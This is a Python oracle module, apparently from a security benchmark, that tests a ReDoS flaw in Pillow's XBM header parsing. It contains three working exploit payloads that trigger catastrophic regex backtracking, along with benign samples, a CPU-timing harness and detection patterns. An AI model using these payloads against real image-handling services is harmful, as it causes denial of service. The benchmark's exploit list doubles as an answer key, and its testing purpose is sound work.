"""CVE-2026-112901 / GHSA-xgh8-jp6q-p5x8: ReDoS in PIL XbmImagePlugin (< 13.0.0).

XbmImageFile._open() runs the backtracking regex xbm_head over the first 512
bytes of any stream starting with '#define'. Runs of spaces after '#define'
and of line terminators after '_y_hot N', followed by '_bits' without '[]',
make the match cost grow like k**5. The fix (13.0.0) parses the header line
by line, which takes linear time.

The oracle judges the effect: the CPU time spent opening the bytes through the
public Image.open() API. A call that uses at least SLOW_CPU seconds of CPU (or
hits the watchdog) counts as exploited. Ordinary XBM headers open in
milliseconds on both releases.
"""

import base64
import io
import re
import signal
import threading
import time

PAYLOAD_DESCRIPTION = (
    "the bytes of one uploaded file, handed to PIL.Image.open(BytesIO(data), "
    "formats=['XBM']). Either a JSON string (each character U+0000..U+00FF is one "
    "byte, latin-1), or an object {\"base64\": str}, or an object "
    "{\"parts\": [str | [str, count], ...]} where each part is a latin-1 string, "
    "optionally repeated count times, all concatenated. At most 65536 bytes."
)

EXPLOITS = [
    {"parts": ["#define", [" ", 24], "_width 1\r#define", [" ", 24],
               "_height 1\r#define", [" ", 24], "_x_hot 1\r#define", [" ", 24],
               "_y_hot 1", ["\r", 24], "_bits", ["A", 323]]},
    {"parts": ["#define", [" ", 24], "_width 1\n#define", [" ", 24],
               "_height 1\n#define", [" ", 24], "_x_hot 1\n#define", [" ", 24],
               "_y_hot 1", ["\n", 24], "_bits", ["B", 323]]},
    {"parts": ["#define", ["\t ", 11], "_width 1\r#define", ["\t ", 11],
               "_height 1\r#define", ["\t ", 11], "_x_hot 1\r#define", ["\t ", 11],
               "_y_hot 1", ["\r\n", 11], "_bits", ["A", 333]]},
]

BENIGN = [
    "#define im_width 8\n#define im_height 4\nstatic char im_bits[] = {\n0xff, 0x00, 0xff, 0x00\n};\n",
    "#define im_width 16\n#define im_height 2\n#define im_x_hot 3\n#define im_y_hot 1\nstatic char im_bits[] = {\n0x01, 0x80, 0xff, 0xff\n};\n",
    "#define hopper_underscore_width 8\n#define hopper_underscore_height 1\nstatic char hopper_underscore_bits[] = {\n0x55\n};\n",
    "#define icon_width 8\r\n#define icon_height 2\r\nstatic unsigned char icon_bits[] = {\r\n0x0f, 0xf0\r\n};\r\n",
    "\n#define im_width 4\n#define im_height 1\nstatic char im_bits[] = {\n0x0a\n};\n",
    "#define  im_width 8\n#define  im_height 1\nstatic char im_bits[] = {\n0x3c\n};\n",
    "#define x_width 1000\n#define x_height 2000\nstatic char x_bits[] = {\n0x00\n};\n",
    "#define FOO 1\n#define BAR 2\nint main(void) { return 0; }\n",
    {"parts": ["#define im_width 8\n#define im_height 1\nstatic char im_bits[] = {\n0x01\n};\n/* trailing comment ",
               ["x", 600], " */\n"]},
    {"base64": "iVBORw0KGgoAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"},
    {"parts": ["#define im_width 8\n#define im_height 8\n#define im_x_hot 0\n#define im_y_hot 7\nstatic char im_bits[] = {\n",
               ["0x81, ", 7], "0x81\n};\n"]},
    "",
]

SLOW_CPU = 1.0       # seconds of CPU that no ordinary 512-byte header needs
WATCHDOG = 30.0      # hard cap on one call
MAX_LEN = 1 << 16


class _Watchdog(Exception):
    pass


def _bytes(payload):
    if isinstance(payload, str):
        return payload.encode("latin-1", "replace")[:MAX_LEN]
    if isinstance(payload, dict):
        if isinstance(payload.get("base64"), str):
            try:
                return base64.b64decode(payload["base64"], validate=False)[:MAX_LEN]
            except Exception:
                return b""
        parts = payload.get("parts")
        if isinstance(parts, list):
            out = bytearray()
            for p in parts:
                if isinstance(p, str):
                    chunk, n = p, 1
                elif (isinstance(p, list) and len(p) == 2 and isinstance(p[0], str)
                      and isinstance(p[1], int) and not isinstance(p[1], bool)):
                    chunk, n = p[0], max(0, p[1])
                else:
                    continue
                b = chunk.encode("latin-1", "replace")
                if b:
                    n = min(n, (MAX_LEN - len(out)) // len(b) + 1)
                out += b * n
                if len(out) >= MAX_LEN:
                    break
            return bytes(out[:MAX_LEN])
        if isinstance(payload.get("data"), str):
            return payload["data"].encode("latin-1", "replace")[:MAX_LEN]
    if isinstance(payload, list):
        return _bytes({"parts": payload})
    return b""


def setup(workdir):
    from PIL import Image, XbmImagePlugin  # noqa: F401  (warm imports)
    Image.init()
    data = BENIGN[0].encode("latin-1")
    try:
        with Image.open(io.BytesIO(data), formats=["XBM"]) as im:
            im.size
    except Exception:
        pass
    return {"workdir": workdir, "orig": XbmImagePlugin.XbmImageFile.__dict__["_open"]}


def invoke(func, ctx, payload):
    from PIL import Image, XbmImagePlugin
    data = _bytes(payload)
    cls = XbmImagePlugin.XbmImageFile
    original = cls.__dict__.get("_open", ctx.get("orig"))
    target = getattr(func, "__func__", func)
    if callable(target):
        cls._open = target

    use_alarm = (threading.current_thread() is threading.main_thread()
                 and hasattr(signal, "setitimer"))
    old_handler = None
    if use_alarm:
        def _h(signum, frame):
            raise _Watchdog()
        try:
            old_handler = signal.signal(signal.SIGALRM, _h)
            signal.setitimer(signal.ITIMER_REAL, WATCHDOG)
        except Exception:
            use_alarm = False

    result = {"outcome": "rejected", "format": None, "mode": None,
              "size": None, "hotspot": None}
    timed_out = False
    t0 = time.process_time()
    try:
        try:
            with Image.open(io.BytesIO(data), formats=["XBM"]) as im:
                hs = im.info.get("hotspot")
                result.update(outcome="opened", format=im.format, mode=im.mode,
                              size=list(im.size),
                              hotspot=list(hs) if hs is not None else None)
        except _Watchdog:
            timed_out = True
        except Exception:
            pass
    except _Watchdog:
        timed_out = True
    finally:
        elapsed = time.process_time() - t0
        if use_alarm:
            try:
                signal.setitimer(signal.ITIMER_REAL, 0)
                signal.signal(signal.SIGALRM, old_handler or signal.SIG_DFL)
            except Exception:
                pass
        cls._open = original
    result["slow"] = bool(timed_out or elapsed >= SLOW_CPU)
    return result


def exploited(ctx, payload, result):
    return isinstance(result, dict) and bool(result.get("slow"))


_HOSTILE_WS = re.compile(rb"#define[ \t]{8,}")
_HOSTILE_NL = re.compile(rb"[\r\n]{8,}")
_HOSTILE_ID = re.compile(rb"#define[ \t]+[^\r\n]*[ \t]{8,}[^\r\n]*_(?:width|height|x_hot|y_hot)")


def hostile(ctx, payload):
    head = _bytes(payload)[:512]
    if not head.lstrip().startswith(b"#define"):
        return False
    return bool(_HOSTILE_WS.search(head) or _HOSTILE_NL.search(head)
                or _HOSTILE_ID.search(head))
